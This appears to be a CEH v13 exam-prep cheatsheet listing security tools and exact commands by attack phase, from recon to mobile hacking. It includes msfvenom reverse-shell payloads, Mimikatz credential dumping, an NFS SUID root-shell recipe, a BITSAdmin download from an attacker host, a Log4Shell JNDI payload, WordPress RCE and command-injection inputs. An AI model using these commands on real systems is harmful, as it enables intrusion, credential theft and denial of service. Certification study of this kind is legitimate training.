---
tags:
  - CEH-v13
  - cheatsheet
  - master-reference
  - all-modules
  - exam-prep
aliases:
  - CEH Master Cheatsheet
  - All Tools Reference
date: 2026-06-25
---

# CEH v13 — Master Tools Cheatsheet (All Modules)

> **How to use this file:** Find the tool or the attack phase you need. Each entry shows: what it does, which module it's from, and the exact command to run. This is your single lookup sheet for the entire exam.

---

## 🗺️ Quick Index by Attack Phase

| Phase | Key Tools |
|---|---|
| Recon / Footprinting | Whois, Netcraft, Maltego, Shodan, TheHarvester, recon-ng, Nmap |
| Network Scanning | Nmap, Hping3, Zenmap |
| Enumeration | nbtstat, snmpwalk, ldapsearch, dig, nslookup, smtp-enum-users |
| Vulnerability Analysis | Nessus, OpenVAS, Nikto |
| System Hacking | Metasploit, msfvenom, Mimikatz, John the Ripper, Responder, showmount (NFS privesc) |
| Malware Analysis | DIE, IDA Pro, OllyDbg, Hybrid Analysis, TCPView, Procmon, BinText |
| Sniffing | Wireshark, macof, Yersinia, bettercap, Cain & Abel |
| Social Engineering | SET (Social-Engineer Toolkit), Netcraft extension |
| DoS / DDoS | LOIC, ISB, msfvenom, Anti DDoS Guardian |
| Session Hijacking | Caido, Hetty, bettercap, Wireshark |
| IDS/Firewall Evasion | Snort, Cowrie, BITSAdmin |
| Web Server Hacking | Netcat, Telnet, Hydra, Nmap NSE, Gobuster, searchsploit |
| Web App Hacking | Burp Suite, OWASP ZAP, WPScan, Wapiti, wafw00f, WhatWeb, Wfuzz, Dirb |
| SQL Injection | sqlmap, OWASP ZAP |
| Wireless Hacking | Aircrack-ng suite (airmon-ng, airodump-ng, aireplay-ng, aircrack-ng) |
| Mobile Hacking | ADB, PhoneSploit-Pro, AndroRAT |
| IoT / OT Hacking | Shodan, Wireshark, can-utils, ICSim |
| Cloud Hacking | AADInternals, AWS CLI, Trivy |
| Cryptography | CyberChef, CryptoForge, BCTextEncoder, VeraCrypt, Hashcat, CrypTool, Advanced Encryption Package, certutil |
| Steganography | SNOW (text), OpenStego / steghide (images) |
| File Integrity | md5sum, certutil, RegShot |
| Load Balancer Detection | lbd |

---

## 1. RECONNAISSANCE & FOOTPRINTING (Modules 02, 03, 13, 14, 18)

| Tool | When to Use | Key Command / Method | Module |
|---|---|---|---|
| **Whois** | Find domain owner, registrar, name servers, IP ranges | `whois domain.com` / whois.com/whois | 02, 18 |
| **Netcraft** | Passive server fingerprinting — tech stack, hosting history, uptime | netcraft.com → query domain (no direct contact with target) | 02, 13 |
| **TheHarvester** | Harvest emails, subdomains, IPs from OSINT sources | `theHarvester -d target.com -b google` | 02 |
| **Maltego** | Relationship mapping — people, domains, IPs, social links | GUI: New Graph → Entity → Run transforms | 02 |
| **Recon-ng** | Modular OSINT framework | `recon-ng` → `marketplace install` → `modules load` → `run` | 02 |
| **Shodan** | Find internet-exposed devices by port/banner/product | `port:1883` (MQTT), `port:502` (Modbus), `port:5555 android` (ADB) | 02, 18 |
| **GHDB** | Google dorks for sensitive data and SCADA systems | `"login" intitle:"scada login"` / exploit-db.com/google-hacking-database | 02, 18 |
| **Netcat (banner grab)** | Grab HTTP server banner manually | `nc -vv target.com 80` → `GET / HTTP/1.0` + `Host: target.com` + 2×Enter | 13 |
| **Telnet (banner grab)** | Legacy banner grab via HTTP | `telnet target.com 80` → `GET / HTTP/1.0` + `Host: target.com` + 2×Enter | 13, 14 |
| **WhatWeb** | Fingerprint web tech stack (CMS, server, frameworks) | `whatweb -v target.com` | 14 |
| **wafw00f** | Detect WAF vendor from HTTP response fingerprinting | `wafw00f https://target.com` | 14 |

---

## 2. NETWORK SCANNING (Module 03)

| Tool | When to Use | Key Flags / Command | Notes |
|---|---|---|---|
| **Nmap** | Port scan, OS detection, service version, script scan | See full table below | Module 03, 13, 14 |
| **Hping3** | Custom packet crafting, stealth scanning, DoS testing | `hping3 -S -p 80 target` (SYN); `hping3 --flood -p 80 target` (DoS) | 03 |
| **Zenmap** | GUI frontend for Nmap | Intense scan = `-T4 -A -v`; Regular scan = `-T3` | 03 |

### Nmap Full Flag Reference

| Flag | Purpose | Example |
|---|---|---|
| `-sS` | TCP SYN scan (stealth) — requires root | `nmap -sS target` |
| `-sT` | TCP Connect scan — no root needed | `nmap -sT target` |
| `-sU` | UDP scan | `nmap -sU target` |
| `-sN` | TCP Null scan — no flags set | `nmap -sN target` |
| `-sF` | TCP FIN scan | `nmap -sF target` |
| `-sX` | Xmas scan — FIN+PSH+URG | `nmap -sX target` |
| `-sA` | ACK scan — firewall rule mapping | `nmap -sA target` |
| `-sI` | Idle/Zombie scan — uses third host | `nmap -sI zombie target` |
| `-sV` | Service/version detection | `nmap -sV target` |
| `-O` | OS detection | `nmap -O target` |
| `-A` | Aggressive: OS + version + scripts + traceroute | `nmap -A target` |
| `-T4` | Timing template 4 (aggressive/fast) | `nmap -T4 target` |
| `-Pn` | Skip host discovery (treat all as up) | `nmap -Pn target` |
| `-p` | Specify port range | `nmap -p 1-1024 target` |
| `-p-` | Scan all 65535 ports | `nmap -p- target` |
| `--script=X` | Run specific NSE script | `nmap --script=http-enum target` |
| `-v` | Verbose output | `nmap -v target` |
| `-oN` | Output to normal text file | `nmap -oN out.txt target` |
| `-oX` | Output to XML | `nmap -oX out.xml target` |

### Nmap NSE Scripts Reference

| Script | Command | Purpose |
|---|---|---|
| `http-enum` | `nmap -sV --script=http-enum target` | Web directory/app enumeration |
| `http-trace` | `nmap --script http-trace -d target` | Detect HTTP TRACE / XST vulnerability |
| `http-waf-detect` | `nmap -p80 --script http-waf-detect target` | Detect WAF/IDS/IPS |
| `hostmap-bfk` | `nmap --script hostmap-bfk --script-args hostmap-bfk.prefix=hostmap- target` | Hostname discovery |
| `smtp-enum-users` | `nmap --script smtp-enum-users target` | SMTP user enumeration |
| `smtp-open-relay` | `nmap --script smtp-open-relay target` | Check if SMTP is open relay |
| `sniffer-detect` | `nmap --script=sniffer-detect target` | Detect NIC in promiscuous mode |

---

## 3. ENUMERATION (Module 04)

| Tool | Protocol | When to Use | Key Command |
|---|---|---|---|
| **nbtstat** | NetBIOS | Enumerate NetBIOS names, MAC, logged user | `nbtstat -a [IP]` (remote); `nbtstat -n` (local) |
| **net use** | SMB/NetBIOS | Create null session, map shares | `net use \\[IP]\IPC$ "" /u:""` |
| **snmpwalk** | SNMP (UDP 161) | Walk SNMP MIB tree — pull system info, interfaces, users | `snmpwalk -v2c -c public [target]` |
| **ldapsearch** | LDAP (TCP 389) | Query Active Directory anonymously | `ldapsearch -x -h [target] -b "dc=domain,dc=com"` |
| **AD Explorer** | LDAP | GUI Browse Active Directory | Connect to DC → browse OU/user structure |
| **dig** | DNS | DNS zone transfer, record queries | `dig axfr @[nameserver] domain.com` |
| **nslookup** | DNS | Windows DNS zone transfer | `nslookup` → `server [ns]` → `ls -d domain.com` |
| **Global Network Inventory** | SNMP/WMI | Agent-free network audit | GUI: add target IP range → scan → view OS/BIOS/Users tabs |
| **smtp-enum-users** | SMTP | Enumerate valid email users via VRFY/EXPN/RCPT | `nmap --script smtp-enum-users [target]` |

---

## 4. VULNERABILITY ANALYSIS (Module 05)

| Tool | When to Use | Key Usage |
|---|---|---|
| **Nessus** | Comprehensive vuln scan — CVEs, misconfigs, compliance | Web UI: Scans → New Scan → Basic Network Scan → add target → Launch |
| **OpenVAS / GVM** | Free alternative to Nessus | `gvm-start` → web UI at https://localhost:9392 |
| **Nikto** | Web server vulnerability scanner — outdated software, default files | `nikto -h http://target.com` |

---

## 5. SYSTEM HACKING (Module 06)

| Tool | When to Use | Key Command |
|---|---|---|
| **msfvenom** | Create malicious payloads (EXE, APK, PHP, etc.) | `msfvenom -p windows/meterpreter/reverse_tcp lhost=[IP] lport=4444 -f exe -o payload.exe` |
| **msfconsole** | Launch listener; use exploits | `msfconsole` → `use multi/handler` → `set PAYLOAD windows/meterpreter/reverse_tcp` → `set LHOST [IP]` → `exploit` |
| **Metasploit (meterpreter)** | Post-exploitation | `sysinfo`, `getuid`, `hashdump`, `upload`, `download`, `shell`, `run post/multi/recon/local_exploit_suggester` |
| **Mimikatz** | Dump Windows credentials from memory | `privilege::debug` → `sekurlsa::logonpasswords` → `lsadump::sam` |
| **John the Ripper** | Offline password cracking — NTLM, MD5, SHA | `john --format=NT hashes.txt --wordlist=rockyou.txt` (NTLM); `john --show --format=NT hashes.txt` (display results) |
| **Hashcat** | GPU hash cracking | `-m 1000` (NTLM); `-m 0` (MD5); `-m 100` (SHA-1); `-m 22000` (WPA) |
| **Responder** | Capture NTLM hashes via LLMNR/NBT-NS poisoning | `responder -I eth0 -rdwv` |

### John the Ripper — Format Flags

| Hash Type | John Flag | Hashcat Mode |
|---|---|---|
| **NTLM / NT** | `--format=NT` | `-m 1000` |
| NTLMv2 (Net-NTLMv2) | `--format=netntlmv2` | `-m 5600` |
| MD5 | `--format=raw-md5` | `-m 0` |
| SHA-1 | `--format=raw-sha1` | `-m 100` |
| WPA-PBKDF2 | N/A | `-m 22000` |
| bcrypt | `--format=bcrypt` | `-m 3200` |

> **NTLM hash location in secretsdump format:** `username:RID:LM_hash:NT_hash:::` — crack the **4th field** (NT hash). `aad3b435b51404eeaad3b435b51404ee` = empty LM hash (LM disabled, ignore it).

### Steganography Tools

| Tool | File Type | Command | Notes |
|---|---|---|---|
| **SNOW** | `.txt` (whitespace) | `snow -C file.txt` | Hides data in trailing spaces/tabs — invisible to text editors |
| **OpenStego** | `.bmp`, `.jpg` | GUI: Extract Data → select image → output folder | LSB (Least Significant Bit) technique |
| **steghide** | `.bmp`, `.jpg`, `.wav` | `steghide extract -sf image.bmp` | May require passphrase |
| **SilentEye** | `.bmp`, `.jpg`, `.wav` | Windows GUI — Decode tab | |
| **zsteg** | `.png` | `zsteg image.png` | PNG-specific LSB detection |

> **Stego tool selection:** Text file → **SNOW**; BMP/JPG → **OpenStego** or **steghide**; unknown → try all.

### NFS Privilege Escalation (Linux)

Exploit NFS exports with `no_root_squash` to gain root via SUID bash.

```bash
# ATTACKER — check exports, mount, plant SUID bash:
showmount -e [target_IP]               # verify /home exported with no_root_squash
mkdir /tmp/nfs
sudo mount -t nfs [target_IP]:/home /tmp/nfs
sudo cp /bin/bash /tmp/nfs/
sudo chmod +s /tmp/nfs/bash            # set SUID bit

# VICTIM (low-privileged SSH user):
cd /home
./bash -p                              # -p = preserve SUID effective UID = root shell
cat /root/rootflag.txt
```

> **Key condition:** `no_root_squash` on the NFS export (visible in `showmount -e` output). Without it, root is mapped to `nobody` and SUID bash won't grant root.

### msfvenom Payload Types

| Target | Payload | Format |
|---|---|---|
| Windows reverse shell | `windows/meterpreter/reverse_tcp` | `-f exe` |
| Linux reverse shell | `linux/x86/meterpreter/reverse_tcp` | `-f elf` |
| Android RAT | `android/meterpreter/reverse_tcp` | `-f apk` |
| PHP web shell | `php/meterpreter/reverse_tcp` | `-f raw` |
| ASP web shell | `windows/meterpreter/reverse_tcp` | `-f asp` |

---

## 6. MALWARE ANALYSIS (Module 07)

| Tool | Type | When to Use | Key Usage |
|---|---|---|---|
| **DIE (Detect It Easy)** | Static | Identify packer/compiler/architecture of binary | Load binary → check Entropy + Compiler section |
| **IDA Pro Freeware** | Static (Disassembler) | Disassemble binary to assembly; no execution | View → Graphs → Flow chart; Functions tab; Imports tab |
| **OllyDbg** | Dynamic (Debugger) | Execute and debug binary; anti-debug bypass | Set breakpoints on NTDLL/KERNEL32 exception handlers |
| **Hybrid Analysis** | Online Sandbox | Fast automated malware analysis | Upload binary → view Threat Score (0–100), AV results, network calls |
| **TCPView** | Dynamic | Real-time TCP/UDP connections from running processes | Kill/close process connections from GUI |
| **CurrPorts** | Dynamic | Network connections + full process path + user | Pink = unsigned/unversioned process (suspicious) |
| **Process Monitor (Procmon)** | Dynamic | All file/registry/network/process activity | Non-destructive filtering; thread stacks with symbols |
| **Strings** (static) | Static | Extract readable ASCII/Unicode from binary | `strings malware.exe` |
| **PEview** | Static | Inspect PE file headers — find DLL import offsets, sections, RVA vs file offset | Open .exe → SECTION .idata → IMPORT DIRECTORY TABLE → find DLL → read **File Offset** column (exclude leading zeros) |
| **BinText** | Static | Extract readable ASCII/Unicode strings from PE binary; find text position of DLL names | File → Browse → select .exe → scan → search for "KERNEL32" → read File Pos column (hex offset) |
| **`file` command** | Static (ELF) | Identify ELF binary CPU architecture | `file Sample-ELF` → reads e_machine field; output: `x86-64`, `ARM`, `MIPS`, `AARCH64` |
| **RegShot** | Dynamic | Snapshot Windows registry before/after malware run — compare changes | 1st Shot → run malware → 2nd Shot → Compare → report shows Added/Deleted/Modified keys |
| **`sc qc`** | Dynamic | Query Windows service type, start type, binary path | `sc qc [service_name]` → reads `TYPE` field: 1=kernel, 2=share, 4=own |

> **IDA vs OllyDbg:** IDA = disassembler (no execution); OllyDbg = debugger (executes binary)

> **PEview "File pos" vs RVA:** File Position (File Offset) = raw byte offset in the binary file. RVA (Relative Virtual Address) = offset from image base in memory. CEH asks for **File pos** = the leftmost hex column in PEview, not the RVA column.

### ELF Architecture Strings (`file` command output)

| Architecture | `file` Output | Notes |
|---|---|---|
| Intel 64-bit | `x86-64` | Most Linux servers |
| Intel 32-bit | `Intel 80386` | Legacy x86 |
| ARM 32-bit | `ARM` | Embedded, older Android |
| ARM 64-bit | `aarch64` | Modern Android, Apple M1 |
| MIPS | `MIPS` | Routers, IoT devices |
| PowerPC | `PowerPC` | Older Macs, embedded |

### Windows Service Type Codes (`sc qc` output)

| Code | Type Name | Description |
|---|---|---|
| `1` | **kernel** | Kernel-mode driver |
| `2` | **share** | Win32 shared-process service |
| `4` | **own** | Win32 own-process service |
| `16` (0x10) | own (decimal) | Same as 4 |
| `32` (0x20) | share (decimal) | Same as 2 |

---

## 7. SNIFFING (Module 08)

| Tool | When to Use | Key Command / Usage |
|---|---|---|
| **Wireshark** | Capture and analyze network traffic | Filter: `http.request.method == POST` (credentials); `arp` (poisoning); `mqtt` (IoT); `eapol` (WPA handshake) |
| **macof** | Flood CAM table to force switch into hub mode (passive sniffing) | `macof -i eth0` (131K MAC/min) |
| **Yersinia** | DHCP starvation — exhaust IP pool | `yersinia -I` → F2 (DHCP) → x (attacks) → 1 (starvation) |
| **bettercap** | ARP poisoning MITM + sniffing | `bettercap -iface eth0` → `net.probe on` → `net.recon on` → `net.sniff on` |
| **Cain & Abel** | Windows ARP poisoning + credential sniffing | APR tab → + → select victim + gateway → Start ARP |

### Wireshark Key Filters

| Filter | Captures |
|---|---|
| `http.request.method == POST` | Login form submissions (plaintext HTTP) |
| `arp` | ARP traffic — detect ARP poisoning |
| `eapol` | WPA 4-way handshake frames |
| `mqtt` | MQTT IoT protocol packets |
| `mqtt.msgtype == 3` | MQTT PUBLISH messages only (carries Topic + Payload) |
| `modbus` | Modbus TCP (OT/SCADA, port 502) |
| `bootp` | DHCP traffic (all types) |
| `bootp.type == 1` | DHCP Discover packets only |
| `wlan` | 802.11 wireless frames |
| `ftp` | FTP commands and data |
| `dns` | DNS queries and responses |
| `tcp.port == 4444` | Meterpreter/C2 traffic |
| `icmp` | ICMP ping traffic |
| `udp` | All UDP traffic |
| `ip.src == [IP]` | All packets from specific source |

### Wireshark Expert Information (Severity Levels)

Navigate: **Analyze → Expert Information** (or Shift+Ctrl+E)

| Severity | Color | Meaning | DoS Relevance |
|---|---|---|---|
| **Error** | Red | Serious packet errors (malformed, bad checksum) | — |
| **Warning** | Yellow | Unusual conditions (retransmission, OOO packets) | **DoS flood packets appear here** |
| **Note** | Cyan | Notable events (connection established/closed) | — |
| **Chat** | Grey | Low-level info (normal session events) | — |

> **DHCP Starvation (Yersinia) → Wireshark:** Filter `bootp` → find DHCP Discover → expand Bootstrap Protocol → read **Transaction ID** field (unique per fake MAC = the answer for CEH DHCP labs).

### Covert Channel — Covert_TCP (IP ID Field)

**Covert_TCP** hides data inside TCP/IP headers — sends **1 byte per packet**, hidden in the **IP Identification field**.

```
# Wireshark analysis:
1. Filter: ip.src == [sender] && ip.dst == [receiver]
2. Sort by time (packet order)
3. For each packet: Internet Protocol → Identification field
4. IP ID (decimal) → ASCII character
5. Concatenate characters in sequence = hidden message
```

> **IP ID → ASCII:** Example: IP ID `0x0048` = decimal 72 = ASCII 'H'. Build message by reading IP IDs across consecutive packets.

### PCAP DoS / DDoS Analysis (Wireshark Statistics Menu)

| Task | Menu Path | What to Look For |
|---|---|---|
| **Find DoS attacker IP** | Statistics → Endpoints → IPv4 | Sort by Packets — highest count = single attacker |
| **Count DDoS sources** | Statistics → Endpoints → IPv4 | Count unique source IPs (all sending to same victim) |
| **See protocol breakdown** | Statistics → Protocol Hierarchy | Find dominant attack protocol (% of traffic) |
| **Reconstruct credential** | Analyze → Follow → HTTP/TCP Stream | Plaintext username/password in stream |
| **Find attacker conversation** | Statistics → Conversations → IPv4 | Sort by Packets A→B |

---

## 8. SOCIAL ENGINEERING (Module 09)

| Tool | When to Use | Key Usage |
|---|---|---|
| **SET (Social-Engineer Toolkit)** | Clone websites for credential harvesting | `setoolkit` → 1 (Social-Engineering) → 2 (Website Attack) → 3 (Credential Harvester) → 2 (Site Cloner) → enter target URL |
| **Netcraft extension** | Anti-phishing detection | Browser extension shows "Suspected Phishing" banner on known phishing sites |

### SET Menu Navigation (Credential Harvester)
```
1. Social-Engineering Attacks
  → 2. Website Attack Vectors
    → 3. Credential Harvester Attack Method
      → 2. Site Cloner
        → Enter URL to clone
        → SET hosts clone on port 80 (Apache)
```

---

## 9. DoS / DDoS (Module 10)

| Tool | When to Use | Key Usage |
|---|---|---|
| **LOIC** (Low Orbit Ion Cannon) | HTTP/UDP/TCP flood; does NOT spoof source IP | GUI: set target IP/URL → select method → "IMMA CHARGIN MAH LAZER" |
| **ISB** (I'm So Bored) | Windows DoS tool: TCP/UDP/HTTP/ICMP/Slowloris | GUI: set target → choose attack type → configure Threads/Buffer/Interval |
| **UltraDDOS-v2** | Windows DDoS with configurable threads/packets | GUI-based; set target + thread count + packet count |
| **msfvenom + meterpreter** | Build botnet for distributed DoS | `msfvenom -p windows/meterpreter/reverse_tcp lhost=[IP] lport=[PORT] -f exe -o Exploit.exe` → multi/handler → sessions → upload eagle-dos.py → python eagle-dos.py |
| **Anti DDoS Guardian** | Detect and block DoS attacks in real time | Monitors packets; Block IP → session turns RED |

### DoS Attack Vectors

| Type | Tools | Protocol |
|---|---|---|
| SYN Flood | hping3, LOIC | TCP (half-open connections) |
| ICMP Flood | hping3, LOIC | ICMP |
| HTTP Flood | LOIC, ISB, slowloris | HTTP |
| Slowloris | ISB | HTTP (incomplete headers) |
| UDP Flood | LOIC, ISB | UDP |

---

## 10. SESSION HIJACKING (Module 11)

| Tool | When to Use | Key Usage |
|---|---|---|
| **Caido** | Web proxy — intercept and modify HTTP requests in-flight | Set browser proxy → 0.0.0.0:8080 → Intercept tab → toggle Forwarding/Queuing → modify request |
| **Hetty** | Open-source Burp Suite alternative | Access at http://localhost:8080 → Proxy Logs → POST → Body tab (plaintext creds) |
| **bettercap** | ARP poisoning MITM for network session hijacking | `bettercap -iface eth0` → `net.probe on` → `net.sniff on` |
| **Wireshark** | Detect ARP-based session hijacking | Filter: `arp` → many ARP requests from single MAC = ARP poisoning indicator |

---

## 11. EVADING IDS, FIREWALLS, HONEYPOTS (Module 12)

| Tool | When to Use | Key Command |
|---|---|---|
| **Snort** | Configure and run NIPS/IDS; write rules | `-W` (list interfaces); `-dev -i <n>` (sniffer mode); `-i<n> -A console -c snort.conf -l /log -K ascii` (IDS mode) |
| **Cowrie** | Deploy SSH/Telnet honeypot | Port redirect: `iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222`; logs at `var/log/cowrie/cowrie.log` |
| **BITSAdmin** | LOLBin — download payload via HTTP bypassing firewall | `bitsadmin /transfer Exploit.exe http://[attacker]/share/Exploit.exe c:\Exploit.exe` |

### Snort Rule Syntax
```
alert icmp $EXTERNAL_NET any -> $HOME_NET any (msg:"ICMP Ping"; icode:0; itype:8; sid:472; rev:7;)
```

---

## 12. WEB SERVER HACKING (Module 13)

| Tool | When to Use | Key Command |
|---|---|---|
| **Netcat** | Banner grab; raw TCP connection | `nc -vv target.com 80` → `GET / HTTP/1.0` + `Host: target.com` + 2×Enter |
| **Telnet** | Banner grab via HTTP | `telnet target.com 80` → same HTTP request |
| **Nmap http-enum** | Enumerate web directories and apps on server | `nmap -sV --script=http-enum target.com` |
| **Nmap http-trace** | Detect HTTP TRACE method (XST vulnerability) | `nmap --script http-trace -d target.com` |
| **Nmap http-waf-detect** | Detect WAF/IDS/IPS on web server | `nmap -p80 --script http-waf-detect target.com` |
| **Hydra (THC Hydra)** | Brute-force login credentials over FTP, SSH, HTTP, etc. | `hydra -L users.txt -P pass.txt ftp://[target]` |
| **searchsploit** | Find exploits matching service/version from ExploitDB | `searchsploit -t Apache RCE` |
| **Gobuster** | Fast directory/DNS/VHost brute force | `gobuster dir -u http://target -w wordlist.txt` |
| **curl -I** | HTTP header grab — reveals Server, ETag, X-Powered-By, Date | `curl -I http://target.com` |
| **lbd** | Load Balancer Detector — DNS + HTTP-based detection | `lbd eccouncil.org` → output shows LB provider name (e.g., cloudflare) |
| **Clickjacking test** | Check for missing `X-Frame-Options` header (OWASP A05 misconfiguration) | `curl -I http://target` → absent `X-Frame-Options` = vulnerable; also test by embedding in iframe |

### Hydra Flag Reference

| Flag | Meaning |
|---|---|
| `-L` | Username **list** (file) |
| `-l` | Single username |
| `-P` | Password **list** (file) |
| `-p` | Single password |
| `-t` | Threads |
| `-f` | Stop after first valid hit |
| `-s` | Non-default port |
| `-V` | Show every attempt |

---

## 13. WEB APPLICATION HACKING (Module 14)

| Tool | When to Use | Key Command |
|---|---|---|
| **OWASP ZAP** | Web app spider + active vuln scan | `zaproxy` → Automated Scan → enter URL → Attack; Spider tab (URLs/Messages); Alerts tab (vulns) |
| **Burp Suite (Intruder)** | Brute-force web login with wordlists | Proxy intercept login → Send to Intruder → Positions → Cluster Bomb → load wordlists → Start Attack |
| **WPScan** | WordPress plugin/theme/user enumeration + brute force | `wpscan --url http://target --api-token [TOKEN]`; brute force: `wpscan --url http://target/ -U [user] -P /path/to/wordlist.txt` |
| **Wapiti** | Black-box DAST scanner (crawl + fuzz) | `wapiti -u https://target.com` → report at `/root/.wapiti/generated_report/` |
| **wafw00f** | Identify WAF vendor | `wafw00f https://target.com` |
| **WhatWeb** | Fingerprint server-side tech stack | `whatweb -v target.com` |
| **Gobuster** | Directory/DNS/VHost brute force | `gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt` |
| **Dirb** | Directory brute force (older, slower) | `dirb http://target.com` |
| **Wfuzz** | Web application fuzzer — parameters, files, headers | `wfuzz -c -w list.txt --hc 404 http://target/FUZZ` |
| **Sn1per** | Automated recon + vuln scan pipeline | `sniper -t target.com -m web` |

### Burp Suite Intruder Attack Types

| Type | Payload Sets | Use When |
|---|---|---|
| **Sniper** | 1 | Single unknown parameter |
| **Battering Ram** | 1 (same in all positions) | Insert same value everywhere |
| **Pitchfork** | Multiple (parallel 1:1) | Known username + test password list |
| **Cluster Bomb** | Multiple (all combos) | **Unknown username AND password** |

**Success indicator:** HTTP **302** redirect + **different Length** column in Intruder results

### WordPress RCE (wp-upg plugin)
```bash
curl -i 'http://target/wp/wp-admin/admin-ajax.php?action=upg_datatable&field=field:exec:[COMMAND]:NULL:NULL'
# Replace [COMMAND] with: whoami, id, ls, cat /etc/passwd
```

### Hydra — Web Form Brute Force (http-post-form)

```bash
# Syntax: three colon-separated fields in quotes
hydra -l [user] -P wordlist.txt [host] \
  http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials" \
  -V -t 10

# Field breakdown:
# /login            = login page path
# username=^USER^   = username field + placeholder (^USER^ replaced by Hydra)
# password=^PASS^   = password field + placeholder
# :Invalid          = failure string (substring of failed-login page response)

# HTTPS variant:
hydra -l [user] -P wordlist.txt -s 443 -S [host] \
  https-post-form "/login:user=^USER^&pass=^PASS^:Login failed" -V
```

> **Common Hydra modes:** `ftp://`, `ssh://`, `http-post-form`, `https-post-form`, `http-get-form`, `smb://`, `rdp://`

### Parameter Tampering (IDOR)

**Parameter tampering** = modifying URL query parameters or POST body to access data belonging to other users (IDOR — Insecure Direct Object Reference).

```
# Direct URL change:
http://target/user?id=1002  →  change to  http://target/user?id=1003

# Via Burp Suite Intercept:
1. Proxy → Intercept ON
2. Navigate to own profile (id=1001)
3. Intercept GET request → change id value → Forward
4. Response shows different user's data

# Via Burp Repeater:
Send request to Repeater (Ctrl+R) → modify parameter → Send → read Response
```

### DVWA Command Injection Operators

| Operator | Works On | Example |
|---|---|---|
| `&&` | Both (runs second if first succeeds) | `127.0.0.1 && net user` |
| `\|` | Both (always runs second) | `127.0.0.1 \| whoami` |
| `\|\|` | Both (runs second if first fails) | `x \|\| id` |
| `;` | Linux only | `127.0.0.1; cat /etc/passwd` |
| `&` | Both (background + second) | `127.0.0.1 & whoami` |

```cmd
# Count local users (Windows DVWA):
127.0.0.1 && net user
# List all accounts — exclude Administrator and Guest for count

# Linux DVWA:
127.0.0.1; cat /etc/passwd | grep -v nologin | grep -v false
```

### Log4Shell — CVE-2021-44228 (Apache Log4j 2.x RCE)

**Critical (CVSS 10.0)** — affects Apache Log4j 2.x < 2.15.0. Java applications that log user-controlled input are vulnerable.

**Attack vector:** Inject `${jndi:ldap://attacker:1389/exploit}` into any logged field (User-Agent, username, URL parameters, etc.) → Log4j resolves the JNDI lookup → downloads and executes attacker's Java class.

```bash
# Detection via OpenVAS: scan reports "Apache Log4j RCE (Log4Shell)" = Critical
# Or Nmap NSE: nmap --script log4shell [target]

# Exploitation (Python PoC — requires Java + JNDI server on attacker):
python3 log4j_poc.py --target http://[target_IP]:8080/ --lhost [attacker_IP] --lport 9001

# Test payload (in curl User-Agent):
curl -A '${jndi:ldap://[attacker_IP]:1389/a}' http://[target_IP]:8080/

# Metasploit:
use auxiliary/scanner/http/log4shell_scanner
set RHOSTS [target]
run
```

> **Log4j discovery workflow:** OpenVAS scan → identifies Log4Shell on port 8080 (Java app) → confirm with scanner → run PoC exploit → obtain RCE → find RootFlag.txt

---

## 14. SQL INJECTION (Module 15)

| Tool | When to Use | Key Command |
|---|---|---|
| **sqlmap** | Automated SQL injection detection + database dumping | See full commands below |
| **OWASP ZAP** | Detect SQLi vulnerabilities via active scan | Same as Module 14 — Alerts tab → SQL Injection (Red/High) |

### sqlmap Command Chain

```bash
# Step 1: Get session cookie from browser console
# Open DevTools → Console → type: document.cookie → copy value

# Step 2: Enumerate databases
sqlmap -u "http://target/page.aspx?id=1" --cookie="[cookie]" --dbs

# Step 3: Enumerate tables
sqlmap -u "http://target/page.aspx?id=1" --cookie="[cookie]" -D [dbname] --tables

# Step 4: Dump table
sqlmap -u "http://target/page.aspx?id=1" --cookie="[cookie]" -D [dbname] -T [tablename] --dump

# Step 5: OS shell (MSSQL)
sqlmap -u "http://target/page.aspx?id=1" --cookie="[cookie]" --os-shell
# Then: hostname, TASKLIST, whoami, ipconfig
```

### sqlmap Flag Reference

| Flag | Purpose |
|---|---|
| `-u` | Target URL |
| `--cookie` | Session cookie |
| `--dbs` | Enumerate all databases |
| `-D` | Select database |
| `--tables` | Enumerate tables |
| `-T` | Select table |
| `--dump` | Extract all rows |
| `-C` | Select specific columns |
| `--os-shell` | Interactive OS shell |
| `--batch` | Auto-yes to all prompts |
| `--level` | Test depth 1–5 |
| `--risk` | Destructiveness 1–3 |

### SQLi CWE/WASC IDs
- **CWE-89** = SQL Injection
- **WASC-19** = SQL Injection
- **OWASP A03:2021** = Injection

---

## 15. WIRELESS HACKING (Module 16)

| Tool | When to Use | Key Command |
|---|---|---|
| **airmon-ng** | Enable monitor mode on wireless interface | `airmon-ng start wlan0` → creates `wlan0mon`; `airmon-ng check kill` (kill interfering processes) |
| **airodump-ng** | Discover APs and capture WPA handshake | `airodump-ng wlan0mon` (survey); `airodump-ng -c [ch] --bssid [MAC] -w capture wlan0mon` (targeted) |
| **aireplay-ng** | Deauthenticate client to force handshake re-capture | `aireplay-ng --deauth 10 -a [AP_BSSID] -c [client_MAC] wlan0mon` |
| **aircrack-ng** | Crack WPA2 PSK from captured handshake using wordlist | `aircrack-ng -a2 -b [BSSID] -w wordlist.txt capture-01.cap` |
| **Wireshark** | Analyze 802.11 frames from pre-captured .cap file | Filter: `wlan` (all); `eapol` (handshake); `wlan.fc.type_subtype == 0x000c` (deauth) |

### Aircrack-ng Flag Reference

| Flag | Meaning |
|---|---|
| `-a2` | WPA/WPA2 mode |
| `-a1` | WEP mode |
| `-b` | Target BSSID (AP MAC) |
| `-w` | Wordlist path |
| `-e` | Target ESSID (network name) |

### Wireless Attack Cheatsheet

| Attack | Tool | Purpose |
|---|---|---|
| Handshake capture | airodump-ng | Capture WPA 4-way handshake |
| Deauth (force handshake) | aireplay-ng --deauth | Disconnect client so it re-authenticates |
| WPA2 crack | aircrack-ng | Dictionary attack on handshake |
| Wi-Fi sniffing | Wireshark (monitor mode) | Capture 802.11 frames |

### Wireless Encryption Quick Ref

| Protocol | Encryption | Status |
|---|---|---|
| WEP | RC4 + 24-bit IV | ❌ Broken |
| WPA | TKIP (RC4) | ❌ Deprecated |
| WPA2 | **AES-CCMP** | ⚠️ Vulnerable to handshake dict attack |
| WPA3 | SAE (Dragonfly) | ✅ Strong |

---

## 16. MOBILE HACKING (Module 17)

| Tool | When to Use | Key Command |
|---|---|---|
| **ADB (Android Debug Bridge)** | Connect to Android device; file transfer; shell access | `adb connect [IP]:5555`; `adb shell`; `adb pull /sdcard/file /local/`; `adb install app.apk` |
| **PhoneSploit-Pro** | Menu-driven ADB exploitation | `python3 phonesploitpro.py` → Option 1 (connect) → Option 14 (shell) → Option 13 (list apps) |
